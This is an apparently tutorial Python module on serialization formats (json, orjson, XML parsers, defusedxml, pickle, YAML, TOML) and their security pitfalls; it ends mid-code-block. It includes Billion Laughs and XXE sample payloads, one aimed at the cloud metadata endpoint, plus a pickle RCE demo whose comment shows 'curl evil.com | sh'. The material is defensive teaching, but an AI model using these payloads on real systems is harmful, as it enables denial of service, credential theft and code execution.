| [⬅️ Module 06: Datetime, Regex & Logging](06_datetime_regex_logging_and_daily_utils.md) | [🏠 Roadmap](00_README_learning_roadmap.md) | [Module 08: Cryptography & Secrets Security ➡️](08_cryptography_and_secrets_security.md) |
| :--- | :---: | ---: |

# 📦 Module 07: JSON, XML, YAML, TOML & Serialization Security (`json`, `orjson`, `ElementTree`, `lxml`, `xmltodict`, `defusedxml`, `pickle`, `yaml`, `tomllib`)

> **Track B — Daily-Use Standard Library, Formats, Security & CLIs**
> Every library in this module includes: **(a) Description & I/O Signatures**, **(b) Java Equivalent Comparison**, **(c) Pure Python / Without-Library Approach & Why the Library Exists**, **(d) Internal Architecture**, **(e) Performance & Features Comparison**, **(f) Heavily Commented Runnable Examples**, and a **Complete Final Real-Time Project**.

---

## Detailed Plain-English Explanation (Start Here!)

Before comparing these tools to Java, here is what data serialization and format security mean in plain everyday language:

- **Serialization (`json`, `orjson`, `PyYAML`, `tomllib`)**: Programs keep data in memory as objects, lists, and dictionaries, which vanish when the program stops. **Serialization** means turning that in-memory data into a standard text or binary format (like JSON, YAML, or TOML) so you can save it to a file or send it over the network, and **deserialization** turns it back into Python objects. `json` is Python's built-in JSON tool; `orjson` is a super-fast Rust-powered replacement that handles dates and dataclasses out of the box.
- **XML & XPath (`ElementTree`, `lxml`, `xmltodict`)**: XML is a tag-based data format (`<user><name>Ada</name></user>`) common in older enterprise systems, RSS feeds, and SOAP APIs. **XPath** is a query language for navigating XML trees, and `xmltodict` converts simple XML straight into Python dictionaries.
- **XXE & "Billion Laughs" Attacks (`defusedxml`)**: Standard XML parsers can be tricked by malicious XML files—either into reading private files off your server (**XXE — XML External Entity** attack) or into expanding tiny nested entities into gigabytes of text that crash your server (**Billion Laughs** DoS attack). `defusedxml` disables those dangerous XML features so untrusted XML cannot harm your app.
- **Binary Object Serialization (`pickle`)**: `pickle` saves almost any Python object to raw bytes, **but** loading untrusted pickle bytes can execute arbitrary attacker code on your machine. Only ever use `pickle` on data you created yourself.

> 📖 **Need a refresher on any technical term?** See [Module 39: Plain-English Glossary](39_plain_english_glossary_and_internals_explained.md).

---

## For Java Developers

If you are coming from Java (Jackson `ObjectMapper`, JAXB/DOM, SnakeYAML, `ObjectInputStream`), the table below maps each Python library to its Java counterpart.

---

## 📑 Table of Contents

1. [Big-Picture Java-to-Python Serialization Map](#1-big-picture-java-to-python-serialization-map)
2. [`json` (Stdlib) vs `orjson` (Rust-Powered) — High-Speed JSON](#2-json-stdlib-vs-orjson-rust-powered--high-speed-json)
3. [`xml.etree.ElementTree`, `lxml`, and `xmltodict` — XML Parsing & XPath](#3-xmletreeelementtree-lxml-and-xmltodict--xml-parsing--xpath)
4. [`defusedxml` — Defending Against XXE & Billion Laughs Attacks](#4-defusedxml--defending-against-xxe--billion-laughs-attacks)
5. [`pickle` — Binary Object Serialization & Arbitrary Code Execution Risks](#5-pickle--binary-object-serialization--arbitrary-code-execution-risks)
6. [`PyYAML` (`yaml.safe_load`) & `tomllib` — Configuration Formats](#6-pyyaml-yamlsafe_load--tomllib--configuration-formats)
7. [Final Real-Time Project: Secure Multi-Format Config & Feed Normalizer (`poly_convert`)](#7-final-real-time-project-secure-multi-format-config--feed-normalizer-poly_convert)

---

## 1. Big-Picture Java-to-Python Serialization Map

| Format / Task | Java Ecosystem | Python Ecosystem | Security / Performance Rule |
| :--- | :--- | :--- | :--- |
| **JSON (Standard)** | Jackson `ObjectMapper`, Gson | `json` (stdlib) | Great for configs/scripts; `default=` hook for `datetime` |
| **JSON (High-Throughput)** | Jackson Afterburner / DSL-JSON | `orjson` (Rust) / `msgspec` | **5–10x faster**; natively serializes `datetime` & `dataclass` |
| **XML (Stdlib / Fast)** | `DocumentBuilder` (DOM), StAX, JAXB | `xml.etree.ElementTree`, `lxml` | Stdlib `ElementTree` is **vulnerable** to Billion Laughs! |
| **XML $\to$ Dict** | Jackson XML (`XmlMapper`) | `xmltodict` | Quick conversion of SOAP/RSS/XML to Python `dict` |
| **XML Security (XXE)** | `XMLConstants.FEATURE_SECURE_PROCESSING` | **`defusedxml`** | **Always** use `defusedxml` on untrusted XML |
| **Binary Objects** | `ObjectInputStream` (`Serializable`) | `pickle` (stdlib) | **NEVER** `pickle.loads()` untrusted bytes (RCE vulnerability!) |
| **YAML** | SnakeYAML (`SafeConstructor`) | `PyYAML` (`yaml.safe_load`) | **NEVER** use `yaml.load()` without `SafeLoader` |
| **TOML** | `toml4j` | **`tomllib`** (stdlib since Python 3.11) | Read-only in stdlib; use `tomli-w` to write |

---

## 2. `json` (Stdlib) vs `orjson` (Rust-Powered) — High-Speed JSON

### (a) Description & Input/Output (I/O)

- **`json`** (stdlib): Serializes Python primitives (`dict`, `list`, `str`, `int`, `float`, `bool`, `None`) to/from JSON strings or file streams.
  - `json.dumps(obj, *, indent=None, default=None) -> str`
  - `json.loads(s: str | bytes) -> Any`
  - `json.dump(obj, fp)` / `json.load(fp)` (stream directly to/from `open()`).
- **`orjson`** (3rd party, Rust): Drop-in high-speed JSON serializer returning **`bytes`** (`orjson.dumps(obj) -> bytes`) rather than `str`, avoiding an extra UTF-8 decode step when sending HTTP responses.

### (b) Java Equivalent Comparison

In Java, **Jackson** (`objectMapper.writeValueAsString(obj)` / `readValue(json, MyDto.class)`) maps JSON directly to typed POJOs/Records. Python's `json` maps JSON to untyped `dict`/`list` trees; for typed validation like Jackson, Python pairs `orjson` with **Pydantic v2** (covered in Module 14).

### (c) How to Do It WITHOUT `json`/`orjson` & Why We Need Them

Writing a JSON parser manually requires handling UTF-16 surrogate pairs (`\uD83D\uDE00`), escaped control characters, arbitrary nesting, IEEE-754 float edge cases (`NaN`/`Infinity` which are invalid in RFC 8259), and preventing stack overflows on deeply nested `[[[[...` payloads. Both `json` (`_json` C extension) and `orjson` handle RFC 8259 compliance in native machine code.

### (d) How They Work Internally

- **`json` (CPython `_json`)**: Uses a C scanner/encoder (`_json.c`) for `dumps`/`loads`, falling back to pure Python only when custom `default=` or `object_hook=` callbacks are invoked.
- **`orjson`**: Written in **Rust** (`serde` + SIMD UTF-8 validation + `ryu` float formatting). It directly inspects CPython `PyObject` structs in memory without allocating intermediate Python objects, natively serializing `datetime`, `UUID`, `dataclass`, and `numpy.ndarray`.

### (e) Performance & Features Comparison

| Feature | `json` (stdlib) | `orjson` (Rust) |
| :--- | :--- | :--- |
| **Output Type of `dumps`** | `str` | `bytes` (UTF-8) |
| **Speed (`dumps` / `loads`)** | Baseline (1x) | **6–10x faster `dumps`**, **2–3x faster `loads`** |
| **Native `datetime` / `UUID` / `dataclass`** | No (raises `TypeError`, needs `default=`) | **Yes (built-in!)** |
| **Non-`str` dict keys (`{1: "a"}`)** | Coerces `1` $\to$ `"1"` | Needs `option=orjson.OPT_NON_STR_KEYS` |
| **Formatting (`indent=2`)** | Any `int` | `option=orjson.OPT_INDENT_2` |

### (f) Heavily Commented Runnable Examples

```python
import json
from dataclasses import asdict, dataclass
from datetime import datetime, timezone
from typing import Any


@dataclass
class AuditEvent:
    event_id: str
    created_at: datetime
    tags: list[str]


def stdlib_json_default(obj: Any) -> Any:
    """Custom serializer hook for types json.dumps() doesn't know natively."""
    if isinstance(obj, datetime):
        return obj.isoformat()
    if hasattr(obj, "__dataclass_fields__"):
        return asdict(obj)
    raise TypeError(f"Object of type {type(obj).__name__} is not JSON serializable")


def demo_json_vs_orjson() -> None:
    event = AuditEvent("evt_01", datetime.now(timezone.utc), ["auth", "login"])

    # 1. Stdlib json: requires custom `default=` hook
    raw_json = json.dumps(event, default=stdlib_json_default, indent=2)
    print("stdlib json:\n", raw_json)
    parsed = json.loads(raw_json)
    print("Parsed event_id:", parsed["event_id"])

    # 2. orjson (if installed): handles dataclasses & datetimes natively in Rust!
    try:
        import orjson
        fast_bytes = orjson.dumps(event, option=orjson.OPT_INDENT_2)
        print("orjson bytes:\n", fast_bytes.decode("utf-8"))
    except ImportError:
        print("orjson not installed (pip install orjson for 6-10x speedup).")


if __name__ == "__main__":
    demo_json_vs_orjson()
```

---

## 3. `xml.etree.ElementTree`, `lxml`, and `xmltodict` — XML Parsing & XPath

### (a) Description & Input/Output (I/O)

- **`xml.etree.ElementTree` (ET)** (stdlib): Lightweight tree-based XML parser & builder (`ET.fromstring(xml_str) -> Element`, `ET.parse(file) -> ElementTree`).
- **`lxml.etree`** (3rd party, C `libxml2`/`libxslt`): Full XML 1.0, XPath 1.0, XSLT, XSD schema validation, and streaming `iterparse` at C speed.
- **`xmltodict`** (3rd party): Converts XML documents into nested Python `dict`s (`xmltodict.parse(xml) -> OrderedDict/dict`) and back (`xmltodict.unparse(d)`).

### (b) Java Equivalent Comparison

| Python | Java |
| :--- | :--- |
| `xml.etree.ElementTree` | `javax.xml.parsers.DocumentBuilder` (DOM) |
| `ET.iterparse()` / `lxml.etree.iterparse()` | `XMLStreamReader` (**StAX** streaming) |
| `lxml` XSD validation (`XMLSchema`) | `javax.xml.validation.SchemaFactory` |
| `xmltodict` | Jackson `XmlMapper` |

### (c) How to Do It WITHOUT XML Libraries & Why We Need Them

Regexes **cannot** parse XML reliably (nested tags of the same name, CDATA sections, XML namespaces `xmlns:ns="..."`, entity encoding `&lt;`). Proper XML parsers implement the W3C XML state machine and namespace resolution.

### (d) How They Work Internally

- `ElementTree` wraps `pyexpat` (a fast C SAX parser) to build lightweight `Element` nodes (`tag`, `attrib`, `text`, `tail`, children).
- `lxml` binds directly to **libxml2** via Cython, keeping the entire XML DOM in C memory and only materializing Python wrapper objects on demand.

### (e) Performance & Features Comparison

| Feature | `ElementTree` (stdlib) | `lxml.etree` | `xmltodict` |
| :--- | :--- | :--- | :--- |
| **Speed** | Fast (`_elementtree` C) | **Fastest** (`libxml2`) | Moderate (Python dict allocation) |
| **Full XPath 1.0** | Limited subset (`.//tag[@id='1']`) | **Full XPath 1.0 + XSLT + XSD** | None (dict key access) |
| **Security on Untrusted XML** | **Vulnerable** (Billion Laughs) | Safe by default (`resolve_entities=False` in modern versions, still use `defusedxml`) | Uses `expat` (wrap with `defusedxml`!) |

### (f) Heavily Commented Runnable Examples

```python
import xml.etree.ElementTree as ET


SAMPLE_XML = """<?xml version="1.0" encoding="UTF-8"?>
<catalog>
    <book id="bk101" currency="USD">
        <title>Python for Java Devs</title>
        <price>39.99</price>
    </book>
    <book id="bk102" currency="EUR">
        <title>FastAPI in Action</title>
        <price>44.50</price>
    </book>
</catalog>
"""


def parse_catalog_etree(xml_text: str) -> list[dict[str, str]]:
    """Parses XML using stdlib ElementTree (trusted XML only)."""
    root = ET.fromstring(xml_text)
    books = []
    for book_el in root.findall("./book"):
        books.append({
            "id": book_el.attrib.get("id", ""),
            "currency": book_el.attrib.get("currency", "USD"),
            "title": book_el.findtext("title", default=""),
            "price": book_el.findtext("price", default="0.00"),
        })
    return books


if __name__ == "__main__":
    print("Parsed books:", parse_catalog_etree(SAMPLE_XML))
```

---

## 4. `defusedxml` — Defending Against XXE & Billion Laughs Attacks

### (a) Description & Input/Output (I/O)

`defusedxml` is a drop-in security wrapper around Python's stdlib XML parsers (`defusedxml.ElementTree.fromstring`, `defusedxml.minidom`, `defusedxml.sax`) that **blocks XML bombs (Billion Laughs)**, **XXE (XML External Entity) file/SSRF exfiltration**, and DTD retrieval.

### (b) Java Equivalent Comparison

In Java, you must manually configure `DocumentBuilderFactory` with `dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` and `XMLConstants.FEATURE_SECURE_PROCESSING`. In Python, you simply swap `import xml.etree.ElementTree as ET` for `import defusedxml.ElementTree as ET`.

### (c) Why We Need `defusedxml` (The Threat)

Python's stdlib `xml.etree.ElementTree` (via `expat`) allows **internal entity expansion** by default. A 1 KB **Billion Laughs** payload (`<!ENTITY lol9 "&lol8;&lol8;...">`) expands exponentially to **3 GB of RAM**, crashing your service (DoS).

### (d) How `defusedxml` Works Internally

`defusedxml` hooks `expat`'s `EntityDeclHandler`, `UnparsedEntityDeclHandler`, and `ExternalEntityRefHandler` callbacks to **immediately raise `EntitiesForbidden` or `ExternalReferenceForbidden`** the moment a `<!DOCTYPE>` or `<!ENTITY>` declaration is encountered—before any expansion or network/file access occurs.

### (e) Heavily Commented Runnable Examples

```python
BILLION_LAUGHS_XML = """<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
]>
<lolz>&lol2;</lolz>
"""


def safe_parse_untrusted_xml(xml_payload: str) -> None:
    try:
        import defusedxml.ElementTree as SafeET
        from defusedxml.common import DefusedXmlException
    except ImportError:
        print("Install `pip install defusedxml` to test XXE/Entity blocking.")
        return

    try:
        SafeET.fromstring(xml_payload)
    except DefusedXmlException as exc:
        print(f"[BLOCKED ATTACK] {type(exc).__name__}: {exc}")


if __name__ == "__main__":
    safe_parse_untrusted_xml(BILLION_LAUGHS_XML)
```

---

## 5. `pickle` — Binary Object Serialization & Arbitrary Code Execution Risks

### (a) Description & Input/Output (I/O)

`pickle` serializes arbitrary Python object graphs (custom classes, functions, cyclic references) into a binary byte stream (`pickle.dumps(obj) -> bytes`, `pickle.loads(data) -> Any`).

### (b) Java Equivalent Comparison

`pickle` is Python's equivalent of **Java Serialization (`ObjectOutputStream` / `ObjectInputStream`)**—and carries the **exact same catastrophic deserialization RCE vulnerability** (like Java gadget chains in Apache Commons Collections).

### (c) Security Warning: Why You Must NEVER `pickle.loads()` Untrusted Data

`pickle` is **not** a passive data format like JSON—it is a **stack-based virtual machine**! Every pickle stream contains opcodes (`GLOBAL`, `REDUCE`) that tell the Python interpreter: *"import module X, look up function Y, and call it with arguments Z"*. An attacker can craft a 40-byte pickle payload that runs `os.system("rm -rf /")` or opens a reverse shell the instant `pickle.loads()` is called.
- **Safe uses**: Local ML model checkpoints you generated yourself, or `multiprocessing` IPC over private pipes.
- **Never use for**: Cookies, Redis caches exposed to untrusted input, HTTP APIs, or user-uploaded files. Use **JSON / `orjson` / MessagePack / `safetensors`** instead!

### (d) How `pickle` Works Internally

`pickle` encodes objects as opcodes for a stack VM (`_pickle` C module). During `dumps()`, it calls `__reduce__()` on objects to record `(callable, args)`. During `loads()`, the VM executes those opcodes sequentially on an internal stack to reconstruct the object graph.

### (e) Heavily Commented Runnable Examples

```python
import pickle


class MaliciousPayload:
    """Demonstrates how __reduce__ executes arbitrary code during pickle.loads()."""
    def __reduce__(self):
        # In a real attack, this would be (os.system, ("curl evil.com | sh",))
        # Here we safely call print() to prove code execution happens on loads()!
        return (print, ("[SECURITY DEMO] Arbitrary code executed during pickle.loads()!",))


if __name__ == "__main__":
    poisoned_bytes = pickle.dumps(MaliciousPayload())
    print(f"Serialized malicious payload ({len(poisoned_bytes)} bytes): {poisoned_bytes!r}")
    # Deserializing immediately triggers the embedded callable:
    _ = pickle.loads(poisoned_bytes)
```

---

## 6. `PyYAML` (`yaml.safe_load`) & `tomllib` — Configuration Formats

### (a) Description & Input/Output (I/O)

- **`PyYAML` (`yaml`)**: Parses YAML 1.1 (`yaml.safe_load(stream) -> Any`, `yaml.safe_dump(data) -> str`).
- **`tomllib`** (stdlib in Python 3.11+, PEP 680): Parses TOML (`pyproject.toml`) cleanly (`tomllib.loads(s: str) -> dict`, `tomllib.load(binary_fp) -> dict`). Note: `tomllib.load()` requires a **binary** file (`open("pyproject.toml", "rb")`)!

### (b) Java Equivalent Comparison

- `PyYAML` $\leftrightarrow$ **SnakeYAML** (`new Yaml(new SafeConstructor(...))`).
- `tomllib` $\leftrightarrow$ `toml4j` / `jackson-dataformat-toml`.

### (c) Security & Why We Need `yaml.safe_load`

Just like `pickle` and SnakeYAML's default constructor, **`yaml.load(text, Loader=yaml.FullLoader/UnsafeLoader)`** supports `!!python/object/apply:os.system` tags that execute arbitrary code! **Always use `yaml.safe_load()`**.

### (d) Heavily Commented Runnable Examples

```python
import io
import tomllib  # Built into Python 3.11+


SAMPLE_TOML = """
[service]
name = "billing-api"
port = 8080
features = ["metrics", "tracing"]
"""


def demo_tomllib_and_yaml() -> None:
    # 1. tomllib.loads() takes str; tomllib.load() takes binary file ("rb")!
    cfg = tomllib.loads(SAMPLE_TOML)
    print("TOML service config:", cfg["service"])

    # 2. PyYAML safe_load (never yaml.load without SafeLoader!)
    try:
        import yaml
        yaml_cfg = yaml.safe_load("service:\n  name: billing-api\n  port: 8080\n")
        print("YAML safe_load:", yaml_cfg)
    except ImportError:
        print("PyYAML not installed (pip install pyyaml).")


if __name__ == "__main__":
    demo_tomllib_and_yaml()
```

---

## 7. Final Real-Time Project: Secure Multi-Format Config & Feed Normalizer (`poly_convert`)

This production utility ingests **JSON**, **XML** (protected against XXE/Billion Laughs), and **TOML** feeds, normalizes them into a canonical Python schema, and outputs high-speed JSON.

```python
"""
poly_convert.py — Secure Multi-Format Config & Feed Normalizer
Demonstrates: json, ElementTree (with DOCTYPE/ENTITY guard), tomllib, dataclasses
"""
import json
import re
import tomllib
import xml.etree.ElementTree as ET
from pathlib import Path
from typing import Any, Dict


# Defense-in-depth regex guard if defusedxml is unavailable in minimal environments
FORBIDDEN_XML_DECL_RE = re.compile(r"<!(DOCTYPE|ENTITY)\b", re.IGNORECASE)


def parse_xml_safely(xml_text: str) -> Dict[str, Any]:
    """
    Parses XML safely. Prefers defusedxml if installed; otherwise enforces
    strict rejection of DOCTYPE/ENTITY declarations before calling ElementTree.
    """
    try:
        import defusedxml.ElementTree as SafeET
        root = SafeET.fromstring(xml_text)
    except ImportError:
        if FORBIDDEN_XML_DECL_RE.search(xml_text):
            raise ValueError("Security violation: DOCTYPE/ENTITY declarations are forbidden.")
        root = ET.fromstring(xml_text)

    def _elem_to_dict(el: ET.Element) -> Any:
        children = list(el)
        if not children:
            return (el.text or "").strip()
        result: Dict[str, Any] = {}
        for child in children:
            val = _elem_to_dict(child)
            if child.tag in result:
                if not isinstance(result[child.tag], list):
                    result[child.tag] = [result[child.tag]]
                result[child.tag].append(val)
            else:
                result[child.tag] = val
        return result

    return {root.tag: _elem_to_dict(root)}


def normalize_config(raw_text: str, fmt: str) -> str:
    """Normalizes JSON, TOML, or XML input into canonical indented JSON."""
    fmt = fmt.lower().strip()
    if fmt == "json":
        data = json.loads(raw_text)
    elif fmt == "toml":
        data = tomllib.loads(raw_text)
    elif fmt == "xml":
        data = parse_xml_safely(raw_text)
    else:
        raise ValueError(f"Unsupported format: {fmt}")

    return json.dumps({"normalized_from": fmt, "payload": data}, indent=2, sort_keys=True)


if __name__ == "__main__":
    toml_in = '[app]\nname = "orders"\nreplicas = 3\n'
    xml_in = "<app><name>orders</name><replicas>3</replicas></app>"

    print("--- Normalized TOML ---\n" + normalize_config(toml_in, "toml"))
    print("--- Normalized XML ---\n" + normalize_config(xml_in, "xml"))

    # Verify XXE / Billion Laughs defense
    try:
        parse_xml_safely('<!DOCTYPE x [<!ENTITY a "1">]><x>&a;</x>')
    except Exception as exc:
        print(f"\n[OK] Blocked malicious XML: {exc}")
```

---

## 🔬 Low-Level Serialization, Parser & Memory Internals

> **Why this matters**: Serialization sits on the critical path of every API, event bus, and config loader. Choosing the wrong parser or default settings causes 10x RAM amplification OOM kills, silent IEEE 754 financial rounding bugs, XXE / Billion Laughs XML DoS attacks, and `pickle` remote code execution (RCE).

### 1. `json` (`_json` C Extension) vs `orjson` (Rust + SIMD) vs `msgspec`

Python's stdlib `json` uses a C accelerator (`_json`), yet it still pays heavy CPython allocation costs:
- **Stdlib `json`**:
  - `json.dumps()` returns a Python `str` (which must then be `.encode("utf-8")` to `bytes` before writing to a socket or file—a second copy!).
  - `json.dumps()` does **not** natively serialize `dataclass`, `datetime`, `UUID`, or `numpy` types without a slow Python-level `default=` callback.
  - Accepts non-standard `NaN`, `Infinity`, `-Infinity` by default (`allow_nan=True`), which **violates RFC 8259** and crashes PostgreSQL `jsonb`, `jq`, and browser `JSON.parse()`!
- **`orjson`** (Rust + `serde` + SIMD):
  - Uses **SIMD (`AVX2` / `NEON`)** for UTF-8 validation and string escaping.
  - Uses **`ryu`** / **`itoa`** algorithms for ultra-fast float and integer formatting.
  - Returns **`bytes` directly** (zero extra `.encode("utf-8")` copy) and natively serializes `dataclass`, `datetime` (RFC 3339), `UUID`, and `numpy.ndarray` in Rust without calling back into Python bytecode.
  - Strictly rejects `NaN`/`Infinity` (serializing them as `null` per RFC 8259).
- **`msgspec`** (C extension): Combines schema validation + decoding into a single C pass (no intermediate `dict` allocation when decoding directly into `msgspec.Struct` or `TypedDict`).

```python
import json
from decimal import Decimal


def strict_rfc8259_dumps(obj: object) -> bytes:
    """
    Serializes to UTF-8 JSON bytes strictly conforming to RFC 8259:
    rejects NaN/Infinity and uses compact separators.
    """
    text = json.dumps(
        obj,
        allow_nan=False,          # Rejects float('nan'), float('inf') -> ValueError
        separators=(",", ":"),    # Removes whitespace (~15-30% smaller wire payload)
        ensure_ascii=False,       # Emits raw UTF-8 instead of \uXXXX escapes
    )
    return text.encode("utf-8")


def parse_financial_json(raw_json: str) -> object:
    """Parses JSON numbers into exact Decimal instead of binary IEEE 754 float."""
    return json.loads(raw_json, parse_float=Decimal)
```

### 2. IEEE 754 Precision Traps & JavaScript `MAX_SAFE_INTEGER` (`2^53 - 1`)

- **Float Rounding**: `json.loads('{"price": 19.99}')` creates a binary `float`, where `0.1 + 0.2 == 0.30000000000000004`. Always use `parse_float=Decimal` when reading monetary amounts, and serialize money as strings (`"19.99"`) or integer minor units (`1999` cents).
- **64-bit Snowflake / Twitter / Stripe IDs**: JSON has no separate `int64` type—JavaScript (`Number`) represents all numbers as IEEE 754 `float64`, which loses integer precision above **`2**53 - 1` (`9,007,199,254,740,991`)**! Always serialize 64-bit IDs as JSON strings (`"id": "1844674407370955161"`).

### 3. DOM Memory Amplification vs Streaming (NDJSON & `iterparse`)

Calling `json.loads()` on a **200 MB** JSON array does **not** use 200 MB of RAM:
- Every JSON object becomes a Python `dict` (~240+ bytes overhead), every key/string becomes a `PyUnicodeObject` (~50+ bytes), and every number becomes a `PyLongObject` / `PyFloatObject` (~28+ bytes).
- **10x–15x RAM Amplification**: A 200 MB JSON file routinely expands to **2.5 GB–3.0 GB** in CPython heap!
- **Solution**:
  - For JSON logs/exports: Use **NDJSON / JSON Lines** (`\n`-delimited JSON objects) and stream line by line in $O(1)$ RAM.
  - For XML: Use `iterparse(..., events=("end",))` and **clear processed elements** (and preceding siblings in `lxml`).

### 4. `lxml` (`libxml2` C Tree) vs `ElementTree` & `iterparse` Memory-Leak Trap

`lxml.etree` wraps the C library `libxml2`, providing XPath 1.0, XSLT, XSD validation, and C-speed `iterparse`.
- **The Silent `iterparse` Memory Leak**: Calling `elem.clear()` alone frees `elem`'s children and text, **but leaves empty `<item/>` shells attached to the root parent**! Over 10 million XML elements, those empty shells still OOM-kill the worker.
- **The Fix**: In `lxml`, delete preceding siblings (`while elem.getprevious() is not None: del elem.getparent()[0]`); in stdlib `ElementTree`, track `root` on `"start"` and call `root.clear()` periodically.

```python
import xml.etree.ElementTree as ET
from pathlib import Path
from typing import Iterator


def stream_xml_records_stdlib(xml_path: Path, record_tag: str) -> Iterator[dict[str, str]]:
    """
    Streams a multi-GB XML file in O(1) memory using stdlib ElementTree.iterparse.
    Clears the root element after each completed record to prevent RAM growth.
    """
    context = ET.iterparse(xml_path, events=("start", "end"))
    _, root = next(context)  # Capture root element on first 'start' event

    for event, elem in context:
        if event == "end" and elem.tag == record_tag:
            yield {child.tag: (child.text or "").strip() for child in elem}
            root.clear()  # Frees all previously parsed record nodes from RAM
```

### 5. XML Security: XXE, SSRF & Billion Laughs (`defusedxml` Internals)

Stdlib `xml.etree.ElementTree` uses `expat`, which disables external entity fetching by default, **but is still vulnerable to Billion Laughs (Entity Expansion / Quadratic Blowup)** in older/unpatched `expat` or if `lxml` is used with `resolve_entities=True`!

```xml
<!-- Billion Laughs (Exponential Entity Expansion DoS): 1 KB payload -> 3 GB RAM! -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>

<!-- XXE (External Entity Injection): Reads /etc/passwd or hits AWS IMDS 169.254.169.254 -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<foo>&xxe;</foo>
```

- **`defusedxml`** hooks `expat` callbacks (`EntityDeclHandler`, `UnparsedEntityDeclHandler`, `ExternalEntityRefHandler`) to **forbid DTDs and entities entirely** (`forbid_dtd=True`, `forbid_entities=True`, `forbid_external=True`).
- If using `lxml.etree` directly, always construct a hardened parser:
  `XMLParser(resolve_entities=False, no_network=True, dtd_validation=False, load_dtd=False)`.

### 6. `pickle` VM Stack-Machine Opcodes & Arbitrary Code Execution (RCE)

`pickle` is **not** a passive data format—it is a **stack-based bytecode virtual machine** (`pickletools.dis()`).
When `pickle.loads(data)` executes the `GLOBAL` + `REDUCE` opcodes, it imports **any Python module** (`os`, `subprocess`, `builtins.eval`) and calls it with attacker-controlled arguments!

```python
import io
import pickle
import pickletools


class ExploitDemo:
    def __reduce__(self):
        # Demonstrates what malicious pickle payloads emit (safe echo, never run untrusted!)
        return (print, ("[SECURITY DEMO] Arbitrary callable invoked during unpickle!",))


def inspect_pickle_opcodes(payload: bytes) -> str:
    """Disassembles pickle opcodes without executing them (safe inspection)."""
    buf = io.StringIO()
    pickletools.dis(payload, out=buf)
    return buf.getvalue()
```

---

## 🚨 Production War Room: Real-World Incident RCAs

### Incident 1: OOM Kill from `json.loads()` on a 350 MB Partner Export
- **Symptom**: Kubernetes ingestion pod (2 GB RAM limit) was repeatedly `OOMKilled` (`Exit Code 137`) whenever a partner uploaded a 350 MB `.json` catalog.
- **Root Cause**: `json.loads(path.read_text())` held the 350 MB raw string + 350 MB UTF-8 bytes + ~3.8 GB of Python `dict`/`str`/`list` objects simultaneously (> 4.5 GB peak RSS).
- **Fix**: Switched partner feed format to **NDJSON** (streamed line-by-line in 12 MB RAM) and used `ijson` / chunked streaming for legacy array payloads.

### Incident 2: Silent Financial Drift & PostgreSQL `jsonb` Crash (`NaN` + `float`)
- **Symptom**: Ledger totals drifted by `$0.01–$0.04` per 10,000 invoices, and downstream PostgreSQL `INSERT ... ::jsonb` failed with `ERROR: invalid input syntax for type json: Token "NaN" is invalid`.
- **Root Cause**:
  1. `json.loads()` decoded `"amount": 19.99` as IEEE 754 `float`.
  2. A division-by-zero metric produced `float("nan")`, which Python's `json.dumps()` silently serialized as bare `NaN` (`allow_nan=True` default).
- **Fix**: Enforced `allow_nan=False` on all `json.dumps()` calls, `parse_float=Decimal` on financial `json.loads()`, and string-encoded monetary decimals.

### Incident 3: XXE & Billion Laughs DoS on B2B XML Invoice Endpoint
- **Symptom**: An attacker sent a 2 KB XML invoice containing nested `<!ENTITY>` definitions, pinning 4 Gunicorn workers at 100% CPU and 8 GB RAM.
- **Root Cause**: Endpoint used `lxml.etree.fromstring(body)` with default parser settings (`resolve_entities=True` in older `lxml` versions).
- **Fix**: Replaced with `defusedxml.ElementTree.fromstring()` (or `lxml.etree.XMLParser(resolve_entities=False, no_network=True, huge_tree=False)`).

### Incident 4: `pickle.loads()` Remote Code Execution in Redis Session Cache
- **Symptom**: Security audit flagged a critical RCE: any user who could tamper with a signed-cookie/Redis key or MITM an internal cache could execute arbitrary shell commands.
- **Root Cause**: Session middleware used `pickle.dumps()` / `pickle.loads()` for convenience to store Python objects in Redis.
- **Fix**: Migrated session serialization to `json` / `orjson` with explicit `dataclass` schema deserialization and HMAC-SHA256 integrity verification.

### Incident 5: `lxml.etree.iterparse()` OOM Leak on 12 GB Wikipedia Dump
- **Symptom**: A streaming XML parser using `iterparse` still grew linearly in RAM at ~500 MB/minute and crashed after 15 minutes.
- **Root Cause**: Code called `elem.clear()`, which freed child nodes, **but forgot to delete `elem`'s previous siblings** from the parent node (`del elem.getparent()[0]`), leaving millions of empty `<page/>` elements in the tree.
- **Fix**: Added `while elem.getprevious() is not None: del elem.getparent()[0]`, flattening memory usage to a constant 32 MB across the entire 12 GB file.

---

## 🛠️ 15+ Production Deep-Dive Scenarios (Heavily Commented)

### Scenario 1: Streaming NDJSON (JSON Lines) Reader & Writer in $O(1)$ Memory
*Why*: Processes multi-GB event logs or database exports line by line without loading the entire array into RAM.

```python
import json
from pathlib import Path
from typing import Any, Dict, Iterable, Iterator


def stream_ndjson(path: Path) -> Iterator[Dict[str, Any]]:
    """Streams an NDJSON file line-by-line, skipping blank lines."""
    with open(path, "r", encoding="utf-8") as f:
        for line_no, raw_line in enumerate(f, start=1):
            stripped = raw_line.strip()
            if not stripped:
                continue
            try:
                obj = json.loads(stripped)
            except json.JSONDecodeError as exc:
                raise ValueError(f"Invalid JSON at line {line_no}: {exc}") from exc
            if not isinstance(obj, dict):
                raise TypeError(f"Expected JSON object at line {line_no}, got {type(obj).__name__}")
            yield obj


def write_ndjson(path: Path, records: Iterable[Dict[str, Any]]) -> int:
    """Writes records as compact RFC 8259 NDJSON lines."""
    count = 0
    with open(path, "w", encoding="utf-8", buffering=65536) as f:
        for rec in records:
            f.write(json.dumps(rec, allow_nan=False, separators=(",", ":"), ensure_ascii=False))
            f.write("\n")
            count += 1
    return count
```

### Scenario 2: Rejecting Duplicate JSON Keys (`object_pairs_hook`)
*Why*: RFC 8259 allows duplicate keys, and Python's `json.loads('{"role":"user","role":"admin"}')` silently takes the **last** value—which can cause parser-differential security bugs between a Python WAF and a Go/Java backend!

```python
import json
from typing import Any, Dict, List, Tuple


